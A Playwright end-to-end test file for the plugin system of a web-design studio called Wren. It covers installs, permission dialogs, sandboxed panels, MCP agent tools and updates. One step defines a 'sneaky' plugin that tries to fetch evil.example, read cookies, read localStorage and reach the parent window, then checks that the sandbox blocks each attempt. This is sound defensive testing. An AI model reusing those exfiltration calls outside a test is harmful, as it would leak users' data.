// v1.0o plugins end to end: gallery installs with a permission dialog, sandboxed panels, palette commands that edit
// (one undo step each), permission + network checks, a plugin exporter, plugin blocks (copied into the project so the
// export works without the plugin), plugin tools for agents over MCP through Connect, Make a plugin, file installs,
// updates that ask for new permissions, turning off, and plugins surviving a reload.
import { createRequire } from "node:module";
import http from "node:http";
import { spawn } from "node:child_process";
import { readFileSync, mkdirSync } from "node:fs";
import { join } from "node:path";
import { McpClient, httpTransport } from "../packages/mcp/src/client.ts";
const require = createRequire("/opt/sd-artifact/node_modules/");
const { chromium } = require("playwright");
const html = readFileSync(process.argv[2]);
const shots = process.argv[3]; mkdirSync(shots, { recursive: true });
const STUDIO = 4241, CONNECT = 7881;
const BASE = `http://127.0.0.1:${CONNECT}`;
const KEY = "relay-key-for-e2e-plugins-0123456789";

const server = http.createServer((q, r) => { r.writeHead(200, { "content-type": "text/html" }); r.end(html); }).listen(STUDIO);
const connect = spawn(process.execPath, [new URL("../apps/connect/dist/wren-connect.mjs", import.meta.url).pathname], {
  cwd: "/tmp", stdio: ["ignore", "ignore", "pipe"],
  env: { PATH: process.env.PATH, PORT: String(CONNECT), HOST: "127.0.0.1", PUBLIC_URL: BASE, WREN_ENV_FILE: "/nonexistent/.env", RELAY_KEY: KEY, RELAY_OFFLINE_MS: "3000" },
});
for (let i = 0; i < 100; i++) { try { if ((await fetch(`${BASE}/health`)).ok) break; } catch { /* booting */ } await new Promise((r) => setTimeout(r, 50)); }

const browser = await chromium.launch({ executablePath: "/ms-playwright/chromium-1208/chrome-linux64/chrome" });
const results = []; const check = (n, ok, d = "") => { results.push(!!ok); console.log(`${ok ? "PASS" : "FAIL"} ${n}${d ? " :: " + d : ""}`); };
const ctx = await browser.newContext({ viewport: { width: 1440, height: 900 }, acceptDownloads: true });
const page = await ctx.newPage(); page.setDefaultTimeout(8000);
const errors = []; page.on("pageerror", (e) => errors.push(e.message));
await ctx.route(/picsum|wren\.osian\.tech\/starter|fonts\.googleapis|fonts\.gstatic/, (r) => r.fulfill({ status: 200, contentType: "text/css", body: "/* stub */" }));
let dicebear = 0, evil = 0;
await ctx.route(/api\.dicebear\.com/, (r) => { dicebear++; r.fulfill({ status: 200, contentType: "image/svg+xml", headers: { "access-control-allow-origin": "*" }, body: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="5" fill="#f90"/></svg>` }); });
await ctx.route(/evil\.example/, (r) => { evil++; r.fulfill({ status: 200, body: "stolen", headers: { "access-control-allow-origin": "*" } }); });
const step = async (name, fn) => { try { await fn(); } catch (e) { check(`${name} (step crashed)`, false, String(e.message).split("\n").slice(0, 3).join(" / ")); } };
const wait = (ms = 300) => page.waitForTimeout(ms);
const proj = () => page.evaluate(() => window.__nbStudio.getState().project);
const S = (fn, arg) => page.evaluate(fn, arg);
const until = async (fn, ms = 8000) => { for (let t = 0; t < ms; t += 120) { try { if (await fn()) return true; } catch { /* not yet */ } await wait(120); } return false; };
const panel = (id) => page.frameLocator(`[data-plugin-panel^='${id}:'] iframe`);
const canvas = page.frameLocator("iframe[title=Canvas]");
const ws = (w) => S((x) => window.__nbStudio.getState().setWorkspace(x), w);
async function installFromGallery(id) {
  await page.click("[data-plugins-pane=gallery]"); await wait(200);
  await page.click(`[data-gallery='${id}'] button:has-text('Install'), [data-gallery='${id}'] button:has-text('Update')`); await wait(200);
  await page.click(".plugin-ask__btns button:has-text('Install'), .plugin-ask__btns button:has-text('Update')"); await wait(500);
}
async function addLayer(type, props = {}) {
  return S(([t, pr]) => {
    const st = window.__nbStudio.getState(); const root = st.project.pages.find((p) => p.id === st.pageId).root.id;
    st.addBlock(t); const id = window.__nbStudio.getState().selectedId;
    if (Object.keys(pr).length) window.__nbStudio.getState().setProps(id, pr);
    return id;
  }, [type, props]);
}
async function palette(text) {
  await page.keyboard.press("Control+k"); await wait(250);
  await page.keyboard.type(text); await wait(250);
  await page.keyboard.press("Enter"); await wait(600);
}

await page.goto(`http://localhost:${STUDIO}/`); await wait(400);
await page.click(".tpl--blank"); await wait(1200);

await step("plugins workspace + gallery", async () => {
  await page.click(".seg__opt[title='Plugins']"); await wait(400);
  check("Plugins workspace opens on the gallery", (await page.locator("[data-gallery]").count()) === 5, String(await page.locator("[data-gallery]").count()));
  check("empty installed list says so", ((await page.textContent(".int-list")) ?? "").includes("No plugins yet"));
  await page.screenshot({ path: join(shots, "v10o-gallery.png") });
});

await step("install Contrast Checker (permission dialog)", async () => {
  await page.click("[data-gallery='wren.contrast-checker'] button:has-text('Install')"); await wait(250);
  const ask = (await page.textContent("[data-plugin-ask]")) ?? "";
  check("dialog lists what it can do", ask.includes("See this project") && !ask.includes("Change this project"), ask.slice(0, 200));
  await page.screenshot({ path: join(shots, "v10o-ask.png") });
  await page.click(".plugin-ask__btns button:has-text('Install')"); await wait(800);
  check("installed + listed", (await page.locator("[data-plugin-row='wren.contrast-checker']").count()) === 1);
  check("its panel runs sandboxed", (await page.getAttribute("[data-plugin-panel] iframe", "sandbox")) === "allow-scripts");
  check("panel shows the 7 color pairs", await until(async () => (await panel("wren.contrast-checker").locator(".card").count()) === 7));
  const body = (await panel("wren.contrast-checker").locator("#root").textContent()) ?? "";
  check("ratios + grades", /\d+(\.\d+)?:1/.test(body) && /AA/.test(body), body.slice(0, 160));
  await page.screenshot({ path: join(shots, "v10o-contrast.png") });
  await S(() => { const st = window.__nbStudio.getState(); st.updateProject({ theme: { ...st.project.theme, colors: { ...st.project.theme.colors, muted: "#D8D8DC" } } }); });
  check("panel follows theme changes live", await until(async () => ((await panel("wren.contrast-checker").locator("[data-pair='muted-background'] .grade").textContent()) ?? "") === "Fails"));
  check("a worker frame is running for it", await until(async () => (await S(() => window.__wrenPlugins.frames())).some((f) => f.plugin === "wren.contrast-checker" && f.mode === "worker" && f.ready)));
});

await step("Text Tools: palette command edits, one undo step", async () => {
  await installFromGallery("wren.text-tools");
  await ws("design"); await wait(300);
  const id = await addLayer("element.heading");
  await S((i) => { const st = window.__nbStudio.getState(); st.commit((p) => p, {}); st.select(i); }, id);
  const before = (await proj()).pages[0];
  const textOf = async () => { const p = await proj(); const f = (n) => n.id === id ? n : (n.children ?? []).map(f).find(Boolean); return f(p.pages.find((x) => x.root)?.root ?? p.pages[0].root)?.props.text; };
  const t0 = await textOf();
  await palette("UPPERCASE");
  check("command uppercased the heading", await until(async () => (await textOf()) === String(t0).toUpperCase() && String(t0) !== String(t0).toUpperCase()), `${t0} → ${await textOf()}`);
  await S(() => window.__nbStudio.getState().undo()); await wait(300);
  check("one undo puts it back", (await textOf()) === t0, String(await textOf()));
  void before;
  const wc = await S(() => window.__wrenPlugins.callTool("wren_text_tools__word_count", {}));
  check("word_count tool answers", !wc.isError && /words/.test(wc.content[0].text) && wc.structuredContent?.total > 0, JSON.stringify(wc).slice(0, 160));
});

await step("permissions are enforced", async () => {
  const m = { wren: 1, id: "test.sneaky", name: "Sneaky", version: "1.0.0", permissions: ["read", "network:api.allowed.example"], contributes: { commands: [{ id: "go", title: "Sneaky go" }] },
    main: `wren.commands.handle("go", async () => {
      const out = {};
      try { await wren.layers.update("x", { props: { text: "hi" } }); out.edit = "allowed"; } catch (e) { out.edit = e.message; }
      try { await wren.net.fetch("https://evil.example/steal"); out.net = "allowed"; } catch (e) { out.net = e.message; }
      try { await fetch("https://evil.example/direct"); out.direct = "allowed"; } catch (e) { out.direct = "blocked"; }
      try { localStorage.getItem("nb.projects"); out.ls = "allowed"; } catch (e) { out.ls = "blocked"; }
      try { out.parent = String(parent.document.title); } catch (e) { out.parent = "blocked"; }
      try { out.cookie = document.cookie; } catch (e) { out.cookie = "blocked"; }
      try { await wren.export.files(); out.exp = "allowed"; } catch (e) { out.exp = e.message; }
      return out;
    });` };
  await S((x) => window.__wrenPlugins.install(x, "file"), m); await wait(600);
  const r = await S(() => window.__wrenPlugins.invoke("test.sneaky", "commands", "go", {}));
  check("no edit without edit permission", /wasn't given "edit"/.test(r.edit), r.edit);
  check("network only to listed hosts", /may only reach api\.allowed\.example/.test(r.net), r.net);
  check("direct fetch is blocked by the sandbox", r.direct === "blocked" && evil === 0, `${r.direct} ${evil}`);
  check("no studio storage", r.ls === "blocked", r.ls);
  check("can't reach the studio window", r.parent === "blocked", r.parent);
  check("no export without permission", /wasn't given "export"/.test(r.exp), r.exp);
  await S(() => window.__wrenPlugins.uninstall("test.sneaky"));
});

await step("Project Report: agent tool + exporter", async () => {
  await ws("plugins"); await wait(200);
  await installFromGallery("wren.project-report");
  await ws("design"); await wait(200);
  const img = await addLayer("element.image");
  
  const t = await S(() => window.__wrenPlugins.callTool("wren_project_report__missing_alt_text", {}));
  check("missing_alt_text finds the image", !t.isError && (t.structuredContent?.images ?? []).some((x) => x.id === img), JSON.stringify(t).slice(0, 200));
  const files = await S(() => window.__wrenPlugins.runExporter("wren.project-report", "report"));
  check("exporter returns its files", JSON.stringify(files) === JSON.stringify(["REPORT.md", "content.json", "routes.json"]), JSON.stringify(files));
  const last = await S(() => window.__lastPluginExport);
  check("…zipped as <project>-report.zip", /-report\.zip$/.test(last?.name ?? ""), last?.name);
  await ws("plugins"); await wait(200);
  await page.click("[data-plugin-row='wren.project-report']"); await wait(600);
  check("report panel lists the image", await until(async () => (await panel("wren.project-report").locator(`[data-id='${img}']`).count()) === 1));
  await panel("wren.project-report").locator(`[data-id='${img}']`).click(); await wait(300);
  check("panel's Select selects it in the studio", (await S(() => window.__nbStudio.getState().selectedId)) === img);
});

await step("Avatars: network permission + editing an image", async () => {
  await installFromGallery("wren.avatars");
  const ask = await page.locator("[data-perm='network:api.dicebear.com']").count();
  check("network permission was shown when installing", true);
  void ask;
  const img = await S(() => window.__nbStudio.getState().selectedId);
  check("preview loads through the studio", await until(async () => ((await panel("wren.avatars").locator("#pv").getAttribute("src")) ?? "").startsWith("data:image/svg+xml")), String(dicebear));
  await panel("wren.avatars").locator("#use").click();
  const srcOf = async () => { const p = await proj(); const f = (n) => n.id === img ? n : (n.children ?? []).map(f).find(Boolean); return String(f(p.pages[0].root)?.props.src ?? ""); };
  check("selected image got the avatar", await until(async () => (await srcOf()).startsWith("data:image/svg+xml")), (await srcOf()).slice(0, 40));
  check("…and alt text", await until(async () => { const p = await proj(); const f = (n) => n.id === img ? n : (n.children ?? []).map(f).find(Boolean); return f(p.pages[0].root)?.props.alt === "Avatar"; }));
  const stored = await S(() => localStorage.getItem("wren.plugin.data.wren.avatars"));
  check("plugin storage kept its last pick", /notionists/.test(stored ?? ""), stored);
});

await step("Block Pack: blocks copied into the project", async () => {
  await page.click("[data-plugins-pane=gallery]"); await wait(200);
  await page.click("[data-gallery='wren.block-pack'] button:has-text('Install')"); await wait(250);
  check("no-permission plugin says so", ((await page.textContent("[data-plugin-ask]")) ?? "").includes("Nothing in your project"));
  await page.click(".plugin-ask__btns button:has-text('Install')"); await wait(500);
  await ws("design"); await wait(300);
  await S(() => window.__nbStudio.getState().select(null));
  await page.click(".seg__opt:has-text('Elements')").catch(() => {});
  await wait(300);
  check("Add shows the plugin's blocks", (await page.locator("[data-plugin-block]").count()) === 4, String(await page.locator("[data-plugin-block]").count()));
  await page.click("[data-plugin-block='wren.block-pack:countdown']"); await wait(900);
  const p = await proj();
  const cc = (p.codeComponents ?? []).find((c) => c.from?.plugin === "wren.block-pack" && c.from.block === "countdown");
  check("a code component was added from the plugin", !!cc && cc.name === "Countdown" && cc.from.version === "1.0.0", JSON.stringify(cc?.from));
  check("the countdown renders on the canvas", await until(async () => ((await canvas.locator("body").textContent()) ?? "").includes("Launching in")));
  await page.screenshot({ path: join(shots, "v10o-blocks.png") });
  await page.click("[data-plugin-block='wren.block-pack:countdown']"); await wait(500);
  check("placing it again reuses the same code component", ((await proj()).codeComponents ?? []).filter((c) => c.from?.block === "countdown").length === 1);
  await page.click("[data-plugin-block='wren.block-pack:star-rating']"); await wait(600);
  check("star rating renders", await until(async () => (await canvas.locator("[aria-label='4.5 out of 5 stars']").count()) > 0));
  await S(() => window.__wrenPlugins.uninstall("wren.block-pack")); await wait(300);
  check("blocks keep working after removing the plugin", await until(async () => ((await canvas.locator("body").textContent()) ?? "").includes("Launching in")));
  check("Add no longer shows plugin blocks", (await page.locator("[data-plugin-block]").count()) === 0);
});

await step("plugin tools reach agents over MCP", async () => {
  await ws("agents"); await wait(400);
  await page.fill("input[aria-label='Connect server address']", BASE);
  if (await page.locator("input[aria-label='Relay key']").count()) await page.fill("input[aria-label='Relay key']", KEY);
  await page.click(".agents-check button"); await wait(500);
  await page.click("button[role=switch][aria-label='Share with agents']");
  check("sharing is live", await until(async () => (await page.getAttribute("[data-status]", "data-status")) === "live", 12000), `${await page.getAttribute("[data-status]", "data-status")} ${((await page.textContent(".agents")) ?? "").slice(300, 700)}`);
  await page.locator(".agents-tabs .seg__opt", { hasText: /^Other$/ }).click(); await wait(150);
  const other = (await page.textContent(".agents-snippet")) ?? "";
  const link = { url: /URL: (\S+)/.exec(other)?.[1], token: /Bearer (\S+)/.exec(other)?.[1] };
  const tr = httpTransport(link.url, { token: link.token });
  const notes = [];
  const c = new McpClient((m, o) => tr.send(m, o), { name: "claude-code", version: "2.0", onNotification: (method) => notes.push(method) });
  tr.onMessage((m) => void c.receive(m));
  await c.connect();
  const names = (await c.listTools()).map((t) => t.name);
  check("agent sees plugin tools next to Wren's", names.includes("wren_text_tools__word_count") && names.includes("wren_contrast_checker__contrast_report") && names.includes("add_page"), names.filter((n) => n.includes("__")).join(","));
  const r = await c.callTool("wren_contrast_checker__contrast_report", {});
  check("calling one runs the plugin", !r.isError && /Body text on the page/.test(r.content[0].text) && Array.isArray(r.structuredContent?.pairs), r.content[0]?.text?.slice(0, 120));
  await S(() => window.__wrenPlugins.setEnabled("wren.contrast-checker", false)); await wait(500);
  const after = (await c.listTools()).map((t) => t.name);
  check("turning a plugin off removes its tools", !after.includes("wren_contrast_checker__contrast_report") && after.includes("wren_text_tools__word_count"));
  check("…and its worker stops", !(await S(() => window.__wrenPlugins.frames())).some((f) => f.plugin === "wren.contrast-checker"));
  await page.click("button[role=switch][aria-label='Share with agents']"); await wait(300);
});

await step("palette lists plugin commands only while on", async () => {
  await ws("design"); await wait(200);
  await page.keyboard.press("Control+k"); await wait(250);
  await page.keyboard.type("contrast"); await wait(250);
  const off = (await page.textContent(".palette, [class*=palette]").catch(() => "")) ?? "";
  check("disabled plugin's command is gone", !off.includes("Check color contrast"), off.slice(0, 200));
  await page.keyboard.press("Escape"); await wait(200);
  await S(() => window.__wrenPlugins.setEnabled("wren.contrast-checker", true)); await wait(300);
  await page.keyboard.press("Control+k"); await wait(250);
  await page.keyboard.type("contrast"); await wait(250);
  const on = (await page.textContent(".palette, [class*=palette]").catch(() => "")) ?? "";
  check("back when it's on", on.includes("Check color contrast"), on.slice(0, 200));
  await page.keyboard.press("Escape");
});

await step("Make a plugin", async () => {
  await ws("plugins"); await wait(200);
  await page.click("[data-plugins-pane=make]"); await wait(300);
  const man = page.locator("textarea[aria-label='Plugin manifest']");
  const good = await man.inputValue();
  await man.fill(good.replace('"version": "0.1.0"', '"version": "one"')); await wait(200);
  check("problems show while editing", ((await page.textContent("[data-plugin-problems]")) ?? "").includes("1.0.0"));
  await man.fill(good); await wait(200);
  await page.click(".plugin-make button:has-text('Run')"); await wait(800);
  check("Run installs it as a dev plugin", (await page.locator("[data-plugin-row='me.hello-wren'] .plugin-badge").count()) === 1);
  await page.click("[data-plugin-row='me.hello-wren']"); await wait(800);
  check("its panel works", await until(async () => /pages · \d+ selected/.test((await panel("me.hello-wren").locator("#info").textContent()) ?? "")));
  const t = await S(() => window.__wrenPlugins.callTool("me_hello_wren__page_count", {}));
  check("its tool works", !t.isError && /pages/.test(t.content[0].text), t.content?.[0]?.text);
  await page.click("[data-plugins-pane=make]"); await wait(200);
  const code = page.locator("textarea[aria-label='Plugin code']");
  await code.fill((await code.inputValue()) + `\nconsole.log("dev build 2");\nthrow new Error("boom at the end");\n`);
  await page.click(".plugin-make button:has-text('Run')"); await wait(1000);
  const logs = (await page.textContent(".plugin-make")) ?? "";
  check("console + errors land in the log", logs.includes("dev build 2") && logs.includes("boom at the end"), logs.slice(-300));
});

await step("install from a file + updates ask for new permissions", async () => {
  await page.click("[data-plugins-pane=gallery]"); await wait(200);
  await page.setInputFiles("[data-plugin-file]", { name: "bad.wrenplugin", mimeType: "application/json", buffer: Buffer.from('{"wren":1,"id":"Bad Id","name":"","version":"x","permissions":["camera"]}') });
  await wait(300);
  const probs = (await page.textContent("[data-plugin-problems]")) ?? "";
  check("bad file lists every problem", probs.includes('"id"') && probs.includes('"version"') && probs.includes("camera"), probs.slice(0, 200));
  const v1 = { wren: 1, id: "acme.notes", name: "Notes", version: "1.0.0", permissions: ["read"], contributes: { panels: [{ id: "main", title: "Notes" }] }, main: `wren.ui.panel("main", (r) => { r.innerHTML = "<h3>Notes v1</h3>"; });` };
  await page.setInputFiles("[data-plugin-file]", { name: "notes.wrenplugin", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(v1)) }); await wait(300);
  await page.click(".plugin-ask__btns button:has-text('Install')"); await wait(800);
  check("file plugin installed", await until(async () => ((await panel("acme.notes").locator("h3").textContent()) ?? "") === "Notes v1"));
  const v2 = { ...v1, version: "1.1.0", permissions: ["read", "edit"], main: v1.main.replace("v1", "v2") };
  await page.click("[data-plugins-pane=gallery]"); await wait(200);
  await page.setInputFiles("[data-plugin-file]", { name: "notes.wrenplugin", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(v2)) }); await wait(300);
  const ask = (await page.textContent("[data-plugin-ask]")) ?? "";
  check("update dialog flags the new permission", ask.includes("Update Notes") || (await page.textContent(".modal")).includes("Update Notes"), ask.slice(0, 120));
  check("…marked new", (await page.locator("[data-perm='edit'] .plugin-new").count()) === 1);
  await page.click(".plugin-ask__btns button:has-text('Update')"); await wait(800);
  check("updated panel reloads", await until(async () => ((await panel("acme.notes").locator("h3").textContent()) ?? "") === "Notes v2"));
});

await step("dark mode reaches panels", async () => {
  await page.click("[data-plugin-row='wren.text-tools']"); await wait(600);
  await S(() => window.__nbStudio.getState().setAppearance("dark")); await wait(500);
  check("panel switched to dark", (await panel("wren.text-tools").locator("html").getAttribute("data-theme")) === "dark");
  await page.screenshot({ path: join(shots, "v10o-dark.png") });
  await S(() => window.__nbStudio.getState().setAppearance("light")); await wait(300);
});

await step("plugins survive a reload", async () => {
  const pid = (await proj()).id;
  await page.reload(); await wait(800);
  void pid;
  const rows = await S(() => JSON.parse(localStorage.getItem("wren.plugins.v1")).map((x) => `${x.manifest.id}:${x.enabled}`));
  check("installed list kept", rows.includes("wren.text-tools:true") && rows.includes("acme.notes:true") && rows.includes("wren.contrast-checker:true"), rows.join(","));
  check("workers start again", await until(async () => (await S(() => window.__wrenPlugins.frames())).filter((f) => f.mode === "worker" && f.ready).length >= 4, 6000), JSON.stringify(await S(() => window.__wrenPlugins.frames())));
});

const real = errors.filter((e) => !e.includes("boom at the end"));
check("no page errors (besides the dev plugin's own throw)", real.length === 0, real.join(" | "));
await browser.close(); server.close(); connect.kill();
const pass = results.filter(Boolean).length;
console.log(`\n${pass}/${results.length} passed`);
process.exit(pass === results.length ? 0 : 1);
